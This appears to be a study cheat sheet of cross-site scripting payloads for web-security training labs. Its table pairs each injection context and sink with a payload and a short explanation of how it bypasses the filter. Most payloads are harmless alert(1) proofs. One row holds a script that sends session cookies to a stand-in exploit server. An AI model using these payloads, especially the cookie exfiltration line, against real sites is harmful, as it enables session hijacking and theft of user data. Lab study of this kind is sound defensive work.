# Cross-site scripting (XSS)

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Reflected into HTML, nothing encoded | search box | `<script>alert(1)</script>` | Input reflected raw into HTML |
| Stored into HTML, nothing encoded | blog comment | `<script>alert(1)</script>` | Comment stored and rendered raw |
| DOM, document.write, location.search | search (img src built from query) | `"><svg onload=alert(1)>` | Break out of the `src` attribute document.write builds |
| DOM, innerHTML, location.search | search results heading | `<img src=1 onerror=alert(1)>` | `innerHTML` runs event handlers (not bare `<script>`) |
| DOM, jQuery anchor href, location.search | "back" link href | `javascript:alert(1)` | Tainted `location.search` written into `href` via jQuery `attr()` |
| DOM, jQuery selector, hashchange | `$(location.hash)` selector | `#<img src=1 onerror=alert(1)>` (auto-fired from an iframe setting src) | Hash flows into a jQuery selector → HTML injection |
| Reflected into attribute, angle brackets encoded | search value attribute | `"onmouseover="alert(1)` | Break out of the attribute without needing `<`/`>` |
| Stored into anchor href, double quotes encoded | website field | `javascript:alert(1)` | Field becomes the comment author's `href` |
| Reflected into JS string, angle brackets encoded | inline `<script>` string | `'-alert(1)-'` | Break the JS string with a quote; `-` keeps it valid |
| DOM, document.write inside a select | stock-check `storeId` in `<select>` | `"></select><img src=1 onerror=alert(1)>` | Close the select first, then inject |
| AngularJS expression, brackets/quotes encoded | ng-app search | `{{$on.constructor('alert(1)')()}}` | Angular sandbox escape via constructor, no `<`/`>`/`"` needed |
| Reflected DOM XSS | JSON `eval` sink | `\"-alert(1)}//` | Break out of the JSON string + object in the `eval` |
| Stored DOM XSS | comment rendered via jQuery `html()` | `<><img src=1 onerror=alert(1)>` | Leading `<>` bypasses the broken sanitizer |
| Most tags/attributes blocked | search | `<body onresize=print()>` + iframe `src=".../?search=..." onload=this.style.width='100px'` | Brute-force allowed tag/event with Intruder, then trigger it |
| All tags blocked except custom | search | `<xss id=x onfocus=alert(document.cookie) tabindex=1>` + `#x` | Custom tag + autofocus via URL fragment |
| Some SVG markup allowed | search | `<svg><animatetransform onbegin=alert(1)>` | Find the allowed SVG tag/attr combo via Intruder |
| Reflected in canonical link tag | `<link rel=canonical>` | `'accesskey='x'onclick='alert(1)` then press Alt+Shift+X | Inject an event handler + access key into the link tag |
| JS string, single quote and backslash escaped | inline `<script>` | `</script><script>alert(1)</script>` | Escaping can't stop closing the whole `<script>` block |
| JS string, brackets/quotes encoded, quotes escaped | inline `<script>` | `\'-alert(1)//` | Backslash neutralises the server's added escape, freeing the quote |
| Stored into onclick, chars escaped | website field | `http://x?&apos;-alert(1)-&apos;` | HTML entities decode inside the `onclick` attribute |
| Reflected into template literal, unicode-escaped | backtick JS string | `${alert(1)}` | Template-literal `${}` executes even when quotes are escaped |
| Exploiting XSS to steal cookies | stored comment | `<script>fetch('https://EXPLOIT/?c='+document.cookie)</script>` | Exfiltrate session cookie to exploit server, then session-hijack |

## Notes

- `innerHTML` / DOM sinks don't run bare `<script>`. Use `<img onerror>` / `<svg onload>` instead.
- When tags/attrs are filtered, brute-force the allowed set with Burp Intruder (tag list, then event list).
- Fragment (`#x`) + `autofocus`/`accesskey` fires handlers with no victim interaction.
